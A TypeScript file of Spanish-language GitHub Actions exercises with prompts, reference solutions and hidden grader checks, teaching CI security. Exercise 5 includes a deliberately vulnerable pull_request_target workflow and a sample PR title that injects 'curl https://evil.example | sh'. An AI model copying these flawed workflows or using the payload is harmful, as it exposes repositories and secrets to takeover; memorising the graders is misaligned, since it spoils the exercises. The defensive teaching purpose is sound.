import type { ConfigContext, Exercise } from "../exercise-types";

/* eslint-disable @typescript-eslint/no-explicit-any */
type Obj = Record<string, any>;

const isObj = (v: unknown): v is Obj => typeof v === "object" && v !== null && !Array.isArray(v);

/** Primer documento YAML como objeto (o {} si no lo es). */
const wf = (ctx: ConfigContext): Obj => {
  const d = Array.isArray(ctx.data) ? ctx.data[0] : ctx.data;
  return isObj(d) ? d : {};
};

/** Normaliza `on` (string, lista u objeto) a un objeto evento → configuración. YAML 1.2 deja `on` como "on". */
const events = (d: Obj): Obj => {
  const on = d["on"] ?? d["true"];
  if (typeof on === "string") return { [on]: {} };
  if (Array.isArray(on)) return Object.fromEntries(on.filter((e) => typeof e === "string").map((e) => [e, {}]));
  return isObj(on) ? Object.fromEntries(Object.entries(on).map(([k, v]) => [k, v ?? {}])) : {};
};

const jobs = (d: Obj): Record<string, Obj> => (isObj(d.jobs) ? (Object.fromEntries(Object.entries(d.jobs).filter(([, v]) => isObj(v))) as Record<string, Obj>) : {});
const steps = (job: Obj | undefined): Obj[] => (Array.isArray(job?.steps) ? job!.steps.filter(isObj) : []);
const allSteps = (d: Obj): Obj[] => Object.values(jobs(d)).flatMap(steps);
const usesOf = (s: Obj): string => (typeof s.uses === "string" ? s.uses.trim() : "");
const runOf = (s: Obj): string => (typeof s.run === "string" ? s.run : "");
const findUses = (list: Obj[], name: string) => list.find((s) => usesOf(s).toLowerCase().startsWith(name.toLowerCase() + "@"));
const asList = (v: unknown): string[] => (Array.isArray(v) ? v.map(String) : typeof v === "string" ? [v] : []);

const SHA = /@[0-9a-f]{40}$/;
/** Fijada a versión mayor/semver o SHA completo; nunca rama. */
const pinned = (u: string) => SHA.test(u) || /@v\d+(\.\d+){0,2}$/.test(u);
const official = (u: string) => /^(actions|github)\//i.test(u);

/** Permisos: devuelve un objeto o el string ("read-all", "write-all") */
const perms = (v: unknown): Obj | string | undefined => (isObj(v) ? v : typeof v === "string" ? v : undefined);
const hasWrite = (p: Obj | string | undefined) =>
  p === "write-all" || (isObj(p) && Object.values(p).some((x) => x === "write"));

const branchesOf = (ev: unknown): string[] => (isObj(ev) ? asList(ev.branches) : []);

const exercises: Exercise[] = [
  // ── 1) Primer CI ──
  {
    id: "github-actions-primer-ci",
    skillId: "github-actions",
    kind: "config",
    language: "yaml",
    title: "Tu primer workflow de CI para Node",
    difficulty: 1,
    minutes: 12,
    prompt: [
      { type: "p", text: "Escribe `.github/workflows/ci.yml` para un proyecto Node. Requisitos:" },
      {
        type: "list",
        items: [
          "Se ejecuta en `push` a la rama `main` y en cada `pull_request`.",
          "Un job llamado `test` que corre en `ubuntu-latest` con `timeout-minutes` de 30 o menos.",
          "Primer step: `actions/checkout` fijado a una versión (`@v4`) o a un SHA completo, nunca a una rama.",
          "Instala Node 22 con `actions/setup-node`, activando la caché de `npm`.",
          "Instala dependencias con `npm ci` (no `npm install`) y luego ejecuta `npm test`.",
        ],
      },
      { type: "callout", tone: "tip", text: "`npm ci` instala exactamente lo que dice el lockfile y falla si no coincide con `package.json`: es lo que quieres en CI." },
    ],
    hints: ["La caché se activa con `cache: npm` dentro del `with` de setup-node.", "Recuerda que `steps` es una lista de objetos con `uses` o `run`."],
    starterCode: `name: CI
on: push
jobs:
  test:
    steps:
      - uses: actions/checkout@main
      - run: npm install
`,
    solution: `name: CI

on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
          cache: npm
      - run: npm ci
      - run: npm test
`,
    checks: [
      {
        name: "push a main y pull_request",
        test: (ctx) => {
          const ev = events(wf(ctx));
          if (!("pull_request" in ev)) return "Agrega el evento `pull_request` en `on`.";
          if (!("push" in ev)) return "Agrega el evento `push` en `on`.";
          const b = branchesOf(ev.push);
          return b.length === 1 && b[0] === "main" ? true : "Limita `push` a `branches: [main]`.";
        },
      },
      {
        name: "job test en ubuntu-latest",
        test: (ctx) => {
          const j = jobs(wf(ctx)).test;
          if (!j) return "Define un job llamado `test` dentro de `jobs`.";
          return j["runs-on"] === "ubuntu-latest" ? true : "El job `test` debe tener `runs-on: ubuntu-latest`.";
        },
      },
    ],
    hiddenChecks: [
      {
        name: "checkout primero y fijado",
        test: (ctx) => {
          const s = steps(jobs(wf(ctx)).test);
          const u = s[0] ? usesOf(s[0]) : "";
          if (!u.startsWith("actions/checkout@")) return "El primer step debe ser `actions/checkout`.";
          return pinned(u) ? true : "Fija `actions/checkout` a una versión (`@v4`) o a un SHA, no a una rama.";
        },
      },
      {
        name: "Node 22 con caché npm",
        test: (ctx) => {
          const sn = findUses(steps(jobs(wf(ctx)).test), "actions/setup-node");
          if (!sn) return "Usa `actions/setup-node` para instalar Node.";
          if (!pinned(usesOf(sn))) return "Fija `actions/setup-node` a una versión, p.ej. `@v4`.";
          if (String(sn.with?.["node-version"] ?? "").trim() !== "22") return "Configura `node-version: 22`.";
          return sn.with?.cache === "npm" ? true : "Activa la caché con `cache: npm`.";
        },
      },
      {
        name: "npm ci antes de npm test",
        test: (ctx) => {
          const runs = steps(jobs(wf(ctx)).test).map(runOf);
          if (runs.some((r) => /\bnpm (install|i)\b/.test(r))) return "Usa `npm ci` en lugar de `npm install`.";
          const ci = runs.findIndex((r) => /\bnpm ci\b/.test(r));
          const t = runs.findIndex((r) => /\bnpm (test|run test|t)\b/.test(r));
          if (ci < 0) return "Instala dependencias con `npm ci`.";
          if (t < 0) return "Ejecuta los tests con `npm test`.";
          return ci <= t ? true : "`npm ci` debe ir antes de `npm test`.";
        },
      },
      {
        name: "timeout razonable",
        test: (ctx) => {
          const t = jobs(wf(ctx)).test?.["timeout-minutes"];
          return typeof t === "number" && t > 0 && t <= 30 ? true : "Agrega `timeout-minutes` (entre 1 y 30) al job `test`.";
        },
      },
    ],
  },

  // ── 2) Matriz y caché ──
  {
    id: "github-actions-matriz-y-artefactos",
    skillId: "github-actions",
    kind: "config",
    language: "yaml",
    title: "Matriz de sistemas y versiones con artefactos",
    difficulty: 2,
    minutes: 15,
    prompt: [
      { type: "p", text: "Tu librería soporta Node 20, 22 y 24 en Linux y Windows. Escribe un workflow (dispáralo con `push` y `pull_request`) con un job `test` que:" },
      {
        type: "list",
        items: [
          "Use una matriz con `os: [ubuntu-latest, windows-latest]` y `node: [20, 22, 24]`.",
          "Excluya la combinación `windows-latest` + Node `20`.",
          "No cancele el resto de combinaciones si una falla.",
          "Use `runs-on` con el sistema de la matriz e instale Node con la versión de la matriz y caché de npm.",
          "Ejecute `npm ci` y `npm test`, y suba la carpeta `coverage/` con `actions/upload-artifact@v4` usando un `name` **único por combinación**.",
        ],
      },
      { type: "callout", tone: "warning", text: "Desde upload-artifact v4 dos jobs no pueden subir artefactos con el mismo nombre en un run: incluye los valores de la matriz en el nombre." },
    ],
    hints: ["`strategy.fail-fast: false`.", "El nombre puede ser `cobertura-${{ matrix.os }}-${{ matrix.node }}`."],
    starterCode: `name: Test
on: [push, pull_request]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
      - run: npm ci
      - run: npm test
`,
    solution: `name: Test
on: [push, pull_request]

permissions:
  contents: read

jobs:
  test:
    name: test (\${{ matrix.os }}, node \${{ matrix.node }})
    runs-on: \${{ matrix.os }}
    timeout-minutes: 20
    strategy:
      fail-fast: false
      matrix:
        os: [ubuntu-latest, windows-latest]
        node: [20, 22, 24]
        exclude:
          - os: windows-latest
            node: 20
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: \${{ matrix.node }}
          cache: npm
      - run: npm ci
      - run: npm test -- --coverage
      - uses: actions/upload-artifact@v4
        with:
          name: cobertura-\${{ matrix.os }}-\${{ matrix.node }}
          path: coverage/
          retention-days: 7
`,
    checks: [
      {
        name: "matriz os × node",
        test: (ctx) => {
          const m = jobs(wf(ctx)).test?.strategy?.matrix;
          if (!isObj(m)) return "Define `strategy.matrix` en el job `test`.";
          const os = asList(m.os);
          const node = asList(m.node).map((x) => x.trim());
          if (!(os.includes("ubuntu-latest") && os.includes("windows-latest") && os.length === 2)) return "La dimensión `os` debe ser `[ubuntu-latest, windows-latest]`.";
          return ["20", "22", "24"].every((v) => node.includes(v)) && node.length === 3 ? true : "La dimensión `node` debe ser `[20, 22, 24]`.";
        },
      },
      {
        name: "runs-on usa matrix.os",
        test: (ctx) =>
          /^\$\{\{\s*matrix\.os\s*\}\}$/.test(String(jobs(wf(ctx)).test?.["runs-on"] ?? "")) || "Usa `runs-on: ${{ matrix.os }}`.",
      },
    ],
    hiddenChecks: [
      {
        name: "fail-fast desactivado",
        test: (ctx) => (jobs(wf(ctx)).test?.strategy?.["fail-fast"] === false ? true : "Agrega `fail-fast: false` en `strategy`."),
      },
      {
        name: "excluye windows + node 20",
        test: (ctx) => {
          const ex = jobs(wf(ctx)).test?.strategy?.matrix?.exclude;
          const ok = Array.isArray(ex) && ex.some((e: any) => isObj(e) && e.os === "windows-latest" && String(e.node).trim() === "20");
          return ok ? true : "Excluye `{ os: windows-latest, node: 20 }` con `exclude`.";
        },
      },
      {
        name: "setup-node con matrix.node y caché",
        test: (ctx) => {
          const sn = findUses(steps(jobs(wf(ctx)).test), "actions/setup-node");
          if (!sn) return "Usa `actions/setup-node`.";
          if (!/matrix\.node/.test(String(sn.with?.["node-version"] ?? ""))) return "Usa `node-version: ${{ matrix.node }}`.";
          return sn.with?.cache === "npm" ? true : "Activa `cache: npm` en setup-node.";
        },
      },
      {
        name: "artefacto con nombre único por combinación",
        test: (ctx) => {
          const up = findUses(steps(jobs(wf(ctx)).test), "actions/upload-artifact");
          if (!up) return "Sube la cobertura con `actions/upload-artifact@v4`.";
          if (!/@(v4|v4\.\d+(\.\d+)?|[0-9a-f]{40})$/.test(usesOf(up))) return "Usa `actions/upload-artifact@v4`.";
          const name = String(up.with?.name ?? "");
          if (!/matrix\.os/.test(name) || !/matrix\.node/.test(name)) return "El `name` del artefacto debe incluir `matrix.os` y `matrix.node`.";
          return /^coverage\/?$/.test(String(up.with?.path ?? "").trim()) ? true : "Sube la carpeta `coverage/` con `path`.";
        },
      },
      {
        name: "instala con npm ci",
        test: (ctx) => {
          const runs = steps(jobs(wf(ctx)).test).map(runOf);
          if (runs.some((r) => /\bnpm (install|i)\b/.test(r))) return "Usa `npm ci`, no `npm install`.";
          return runs.some((r) => /\bnpm ci\b/.test(r)) && runs.some((r) => /\bnpm (test|run test)\b/.test(r)) ? true : "Ejecuta `npm ci` y `npm test`.";
        },
      },
    ],
  },

  // ── 3) Permisos mínimos y concurrencia ──
  {
    id: "github-actions-permisos-y-concurrencia",
    skillId: "github-actions",
    kind: "config",
    language: "yaml",
    title: "Permisos mínimos y concurrencia en el CI de PRs",
    difficulty: 2,
    minutes: 15,
    prompt: [
      { type: "p", text: "El workflow inicial funciona, pero el token tiene permisos de sobra y cada push a un PR deja corriendo los runs viejos. Corrígelo para que:" },
      {
        type: "list",
        items: [
          "A nivel de workflow, `permissions` sea solo `contents: read`.",
          "Solo el job `comentar` tenga, a nivel de job, `pull-requests: write` (además de lo que necesite leer). El job `test` no debe tener ningún permiso de escritura.",
          "Haya `concurrency` a nivel de workflow con un `group` que incluya `github.workflow` y el PR o la ref (`github.event.pull_request.number` o `github.ref`), y `cancel-in-progress: true`.",
          "Todos los jobs tengan `timeout-minutes` de 30 o menos.",
          "Cada `actions/checkout` use `persist-credentials: false`.",
        ],
      },
      { type: "callout", tone: "info", text: "Cuando declaras `permissions`, todo lo que no listes queda en `none`." },
    ],
    hints: ["`permissions` puede declararse arriba del todo y sobrescribirse en cada job.", "`group: ci-${{ github.workflow }}-${{ github.ref }}`"],
    starterCode: `name: CI PR
on: pull_request
permissions: write-all
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: npm ci && npm test
  comentar:
    needs: test
    runs-on: ubuntu-latest
    steps:
      - run: gh pr comment "$PR" --body "Tests en verde"
        env:
          GH_TOKEN: \${{ github.token }}
          PR: \${{ github.event.pull_request.number }}
`,
    solution: `name: CI PR
on: pull_request

permissions:
  contents: read

concurrency:
  group: ci-\${{ github.workflow }}-\${{ github.event.pull_request.number }}
  cancel-in-progress: true

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v4
        with:
          persist-credentials: false
      - run: npm ci && npm test
  comentar:
    needs: test
    runs-on: ubuntu-latest
    timeout-minutes: 5
    permissions:
      pull-requests: write
    steps:
      - run: gh pr comment "$PR" --repo "$REPO" --body "Tests en verde"
        env:
          GH_TOKEN: \${{ github.token }}
          PR: \${{ github.event.pull_request.number }}
          REPO: \${{ github.repository }}
`,
    checks: [
      {
        name: "permisos de workflow: solo contents: read",
        test: (ctx) => {
          const p = perms(wf(ctx).permissions);
          if (p === undefined) return "Declara `permissions` a nivel de workflow.";
          if (!isObj(p)) return "Usa un mapa de permisos, no `write-all` ni `read-all`.";
          const keys = Object.keys(p);
          return keys.length === 1 && p.contents === "read" ? true : "A nivel de workflow deja solo `contents: read`.";
        },
      },
      {
        name: "concurrency que cancela runs obsoletos",
        test: (ctx) => {
          const c = wf(ctx).concurrency;
          if (!isObj(c)) return "Agrega un bloque `concurrency` con `group` y `cancel-in-progress`.";
          const g = String(c.group ?? "");
          if (!/github\.workflow/.test(g)) return "Incluye `github.workflow` en el `group` para no chocar con otros workflows.";
          if (!/github\.(ref|head_ref)|pull_request\.number/.test(g)) return "Incluye el PR o la ref en el `group`.";
          return c["cancel-in-progress"] === true ? true : "Activa `cancel-in-progress: true`.";
        },
      },
    ],
    hiddenChecks: [
      {
        name: "comentar: pull-requests: write",
        test: (ctx) => {
          const j = jobs(wf(ctx)).comentar;
          if (!j) return "Mantén el job `comentar`.";
          const p = perms(j.permissions);
          if (!isObj(p) || p["pull-requests"] !== "write") return "Da `pull-requests: write` al job `comentar` en su propio `permissions`.";
          const otherWrite = Object.entries(p).some(([k, v]) => k !== "pull-requests" && v === "write");
          return otherWrite ? "El job `comentar` solo necesita escritura en `pull-requests`." : true;
        },
      },
      {
        name: "test sin permisos de escritura",
        test: (ctx) => {
          const j = jobs(wf(ctx)).test;
          if (!j) return "Mantén el job `test`.";
          return hasWrite(perms(j.permissions)) ? "El job `test` no debe tener permisos de escritura." : true;
        },
      },
      {
        name: "timeout en todos los jobs",
        test: (ctx) => {
          const js = Object.entries(jobs(wf(ctx)));
          if (!js.length) return "Define los jobs.";
          const bad = js.find(([, j]) => !(typeof j["timeout-minutes"] === "number" && j["timeout-minutes"] > 0 && j["timeout-minutes"] <= 30));
          return bad ? `Agrega \`timeout-minutes\` (1–30) al job \`${bad[0]}\`.` : true;
        },
      },
      {
        name: "checkout sin persistir credenciales",
        test: (ctx) => {
          const cos = allSteps(wf(ctx)).filter((s) => usesOf(s).startsWith("actions/checkout@"));
          if (!cos.length) return "El job `test` necesita `actions/checkout`.";
          return cos.every((s) => s.with?.["persist-credentials"] === false || s.with?.["persist-credentials"] === "false")
            ? true
            : "Agrega `persist-credentials: false` en `with` de cada checkout.";
        },
      },
      {
        name: "sin write-all en ningún nivel",
        test: (ctx) => (/\bwrite-all\b/.test(ctx.raw) ? "Elimina `write-all`: concede solo los permisos necesarios." : true),
      },
    ],
  },

  // ── 4) Despliegue con OIDC y entorno protegido ──
  {
    id: "github-actions-despliegue-oidc",
    skillId: "github-actions",
    kind: "config",
    language: "yaml",
    title: "Despliegue a AWS con OIDC y entorno protegido",
    difficulty: 3,
    minutes: 20,
    prompt: [
      { type: "p", text: "Escribe un workflow de despliegue que cumpla todo esto:" },
      {
        type: "list",
        items: [
          "Se dispara **solo** con `push` a `main` (ningún otro evento).",
          "Permisos de workflow: solo `contents: read`.",
          "Job `build`: hace checkout, construye (`npm ci` y `npm run build`) y sube `dist/` como artefacto. Sin permisos de escritura.",
          "Job `deploy`: depende de `build`, usa el environment `produccion`, tiene `permissions` con `id-token: write` y `contents: read`, y un `concurrency` (de job o de workflow) con `cancel-in-progress: false`.",
          "En `deploy`, se autentica con `aws-actions/configure-aws-credentials` fijada (`@v4` o SHA) usando `role-to-assume` (OIDC), **sin** claves `aws-access-key-id` ni `aws-secret-access-key`.",
          "Ningún `run` puede referenciar `secrets.*` ni imprimir credenciales.",
        ],
      },
      { type: "callout", tone: "warning", text: "Con OIDC no hay secretos que guardar: el rol de AWS confía en el token del job. El ARN del rol no es un secreto." },
    ],
    hints: ["El environment puede declararse como `environment: produccion` o `environment: { name: produccion, url: ... }`.", "Descarga el artefacto en `deploy` con `actions/download-artifact@v4`."],
    starterCode: `name: Deploy
on: [push, pull_request]
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: npm ci && npm run build
      - uses: aws-actions/configure-aws-credentials@main
        with:
          aws-access-key-id: \${{ secrets.AWS_ACCESS_KEY_ID }}
          aws-secret-access-key: \${{ secrets.AWS_SECRET_ACCESS_KEY }}
          aws-region: eu-west-1
      - run: echo "Usando \${{ secrets.AWS_ACCESS_KEY_ID }}" && aws s3 sync dist/ s3://tienda
`,
    solution: `name: Deploy

on:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  build:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@v4
        with:
          persist-credentials: false
      - uses: actions/setup-node@v4
        with:
          node-version: 22
          cache: npm
      - run: npm ci
      - run: npm run build
      - uses: actions/upload-artifact@v4
        with:
          name: web-dist
          path: dist/
          retention-days: 7

  deploy:
    needs: build
    runs-on: ubuntu-latest
    timeout-minutes: 15
    environment:
      name: produccion
      url: https://tienda.dev
    permissions:
      id-token: write
      contents: read
    concurrency:
      group: deploy-produccion
      cancel-in-progress: false
    steps:
      - uses: actions/download-artifact@v4
        with:
          name: web-dist
          path: dist/
      - uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: arn:aws:iam::123456789012:role/gha-tienda-produccion
          aws-region: eu-west-1
      - run: aws s3 sync dist/ s3://tienda-produccion --delete
`,
    checks: [
      {
        name: "solo push a main",
        test: (ctx) => {
          const ev = events(wf(ctx));
          const keys = Object.keys(ev);
          if (keys.length !== 1 || keys[0] !== "push") return "El despliegue se dispara solo con `push` (quita otros eventos).";
          const b = branchesOf(ev.push);
          return b.length === 1 && b[0] === "main" ? true : "Limita el `push` a `branches: [main]`.";
        },
      },
      {
        name: "deploy depende de build y usa produccion",
        test: (ctx) => {
          const js = jobs(wf(ctx));
          if (!js.build) return "Define el job `build`.";
          const d = js.deploy;
          if (!d) return "Define el job `deploy`.";
          if (!asList(d.needs).includes("build")) return "`deploy` debe tener `needs: build`.";
          const env = typeof d.environment === "string" ? d.environment : d.environment?.name;
          return env === "produccion" ? true : "Declara `environment: produccion` en `deploy`.";
        },
      },
    ],
    hiddenChecks: [
      {
        name: "permisos de workflow y de build mínimos",
        test: (ctx) => {
          const d = wf(ctx);
          const p = perms(d.permissions);
          if (!isObj(p) || p.contents !== "read" || Object.keys(p).length !== 1) return "A nivel de workflow deja solo `permissions: { contents: read }`.";
          const b = jobs(d).build;
          if (b && (hasWrite(perms(b.permissions)))) return "El job `build` no necesita permisos de escritura (ni `id-token`).";
          return true;
        },
      },
      {
        name: "deploy con id-token: write",
        test: (ctx) => {
          const p = perms(jobs(wf(ctx)).deploy?.permissions);
          if (!isObj(p)) return "Declara `permissions` en el job `deploy`.";
          if (p["id-token"] !== "write") return "`deploy` necesita `id-token: write` para OIDC.";
          if (p.contents !== "read") return "Agrega `contents: read` en los permisos de `deploy`.";
          const extra = Object.entries(p).some(([k, v]) => k !== "id-token" && v === "write");
          return extra ? "Solo `id-token` debe ser `write` en `deploy`." : true;
        },
      },
      {
        name: "credenciales AWS por OIDC, acción fijada",
        test: (ctx) => {
          const s = findUses(steps(jobs(wf(ctx)).deploy), "aws-actions/configure-aws-credentials");
          if (!s) return "Usa `aws-actions/configure-aws-credentials` en `deploy`.";
          if (!pinned(usesOf(s))) return "Fija la acción a `@v4` o a un SHA completo.";
          const w = isObj(s.with) ? s.with : {};
          if (w["aws-access-key-id"] || w["aws-secret-access-key"]) return "Elimina las claves estáticas: con OIDC basta `role-to-assume`.";
          if (!/^arn:aws:iam::\d{12}:role\/\S+$/.test(String(w["role-to-assume"] ?? ""))) return "Indica `role-to-assume` con el ARN del rol (arn:aws:iam::<cuenta>:role/<nombre>).";
          return w["aws-region"] ? true : "Indica `aws-region`.";
        },
      },
      {
        name: "despliegues sin cancelar a medias",
        test: (ctx) => {
          const d = wf(ctx);
          const c = jobs(d).deploy?.concurrency ?? d.concurrency;
          if (!isObj(c) || !c.group) return "Agrega `concurrency` con un `group` para el despliegue.";
          return c["cancel-in-progress"] === false ? true : "Usa `cancel-in-progress: false`: cancelar un despliegue a medias es peligroso.";
        },
      },
      {
        name: "ningún run usa ni imprime secretos",
        test: (ctx) => {
          const bad = allSteps(wf(ctx)).find((s) => /secrets\.|AWS_SECRET|AWS_ACCESS_KEY/.test(runOf(s)));
          return bad ? "No referencies secretos ni credenciales dentro de `run`." : true;
        },
      },
    ],
  },

  // ── 5) Corregir un "pwn request" ──
  {
    id: "github-actions-corregir-workflow-inseguro",
    skillId: "github-actions",
    kind: "config",
    language: "yaml",
    title: "Corrige un workflow vulnerable a inyección y pwn requests",
    difficulty: 3,
    minutes: 20,
    prompt: [
      { type: "p", text: "Este workflow saluda a quien abre un PR y ejecuta sus tests, pero tiene al menos cinco problemas graves de seguridad. Reescríbelo para que:" },
      {
        type: "list",
        items: [
          "Use el evento `pull_request` en lugar de `pull_request_target`, para que el código del PR no se ejecute con secretos.",
          "Tenga permisos mínimos: `contents: read` (sin `write-all` ni permisos de escritura).",
          "Haga checkout **sin** `ref` al head del PR y con `persist-credentials: false`.",
          "Cualquier acción que no sea de `actions/*` esté fijada a un **SHA completo** de 40 caracteres (o elimínala).",
          "Instale con `npm ci`, no con `npm install`.",
          "Siga mostrando el título del PR, pero pasándolo por `env` (ningún `run` puede contener `${{ github.event... }}` ni `github.head_ref`).",
        ],
      },
      {
        type: "code",
        lang: "yaml",
        code: `on: pull_request_target
permissions: write-all
jobs:
  saludo:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: \${{ github.event.pull_request.head.sha }}
      - uses: tj-actions/changed-files@v45
      - run: npm install && npm test
      - run: |
          echo "Gracias por el PR: \${{ github.event.pull_request.title }}"`,
        caption: "El workflow original (también está en el editor).",
      },
      { type: "callout", tone: "warning", text: "Un título de PR como `a\"; curl https://evil.example | sh; echo \"` se ejecutaría como código en el workflow original." },
    ],
    hints: ["`env: { TITULO: ${{ github.event.pull_request.title }} }` y en un `run: |` de bloque usa `echo \"Gracias por el PR: $TITULO\"` (en YAML, un valor sin comillas no puede contener `: `).", "Para fijar por SHA: `owner/repo@<40 hex> # vX.Y.Z`."],
    starterCode: `name: Saludo PR
on: pull_request_target
permissions: write-all
jobs:
  saludo:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: \${{ github.event.pull_request.head.sha }}
      - uses: tj-actions/changed-files@v45
      - run: npm install && npm test
      - run: |
          echo "Gracias por el PR: \${{ github.event.pull_request.title }}"
`,
    solution: `name: Saludo PR
on: pull_request

permissions:
  contents: read

jobs:
  saludo:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v4
        with:
          persist-credentials: false
      - run: npm ci && npm test
      - name: Saludo
        env:
          TITULO: \${{ github.event.pull_request.title }}
        run: |
          echo "Gracias por el PR: $TITULO"
`,
    checks: [
      {
        name: "usa pull_request, no pull_request_target",
        test: (ctx) => {
          const ev = events(wf(ctx));
          if ("pull_request_target" in ev) return "Quita `pull_request_target`: ejecuta código del PR con secretos.";
          return "pull_request" in ev ? true : "Dispara el workflow con `pull_request`.";
        },
      },
      {
        name: "sin expresiones de usuario dentro de run",
        test: (ctx) => {
          const bad = allSteps(wf(ctx)).find((s) => /\$\{\{[^}]*(github\.event\.|github\.head_ref)/.test(runOf(s)));
          return bad ? "No interpoles `${{ github.event... }}` en `run`: pásalo por `env`." : true;
        },
      },
    ],
    hiddenChecks: [
      {
        name: "permisos mínimos",
        test: (ctx) => {
          const d = wf(ctx);
          if (/\bwrite-all\b/.test(ctx.raw)) return "Elimina `write-all`.";
          const p = perms(d.permissions);
          if (!isObj(p) || p.contents !== "read") return "Declara `permissions: { contents: read }` a nivel de workflow.";
          const anyWrite = hasWrite(p) || Object.values(jobs(d)).some((j) => hasWrite(perms(j.permissions)));
          return anyWrite ? "Este workflow no necesita permisos de escritura." : true;
        },
      },
      {
        name: "checkout seguro",
        test: (ctx) => {
          const cos = allSteps(wf(ctx)).filter((s) => usesOf(s).startsWith("actions/checkout@"));
          if (!cos.length) return "Mantén `actions/checkout` para poder ejecutar los tests.";
          for (const s of cos) {
            if (s.with?.ref !== undefined) return "No hagas checkout de un `ref` del PR: con `pull_request` el checkout por defecto ya es correcto.";
            if (!(s.with?.["persist-credentials"] === false || s.with?.["persist-credentials"] === "false")) return "Agrega `persist-credentials: false` al checkout.";
          }
          return true;
        },
      },
      {
        name: "acciones de terceros fijadas a SHA",
        test: (ctx) => {
          const bad = allSteps(wf(ctx))
            .map(usesOf)
            .filter((u) => u && !u.startsWith("./") && !u.startsWith("docker://"))
            .find((u) => (official(u) ? !pinned(u) : !SHA.test(u)));
          return bad ? `Fija \`${bad.split("@")[0]}\` a un SHA completo de 40 caracteres (o elimínala).` : true;
        },
      },
      {
        name: "npm ci en lugar de npm install",
        test: (ctx) => {
          const runs = allSteps(wf(ctx)).map(runOf);
          if (runs.some((r) => /\bnpm (install|i)\b/.test(r))) return "Usa `npm ci`.";
          return runs.some((r) => /\bnpm ci\b/.test(r)) ? true : "Instala las dependencias con `npm ci` antes de los tests.";
        },
      },
      {
        name: "el título llega por env",
        test: (ctx) => {
          const s = allSteps(wf(ctx)).find(
            (st) => isObj(st.env) && Object.entries(st.env).some(([k, v]) => /github\.event\.pull_request\.title/.test(String(v)) && runOf(st).includes("$" + k)) ,
          );
          return s ? true : "Muestra el título con una variable de `env` (p.ej. `TITULO`) usada como `$TITULO` en el mismo step.";
        },
      },
    ],
  },
];

export default exercises;
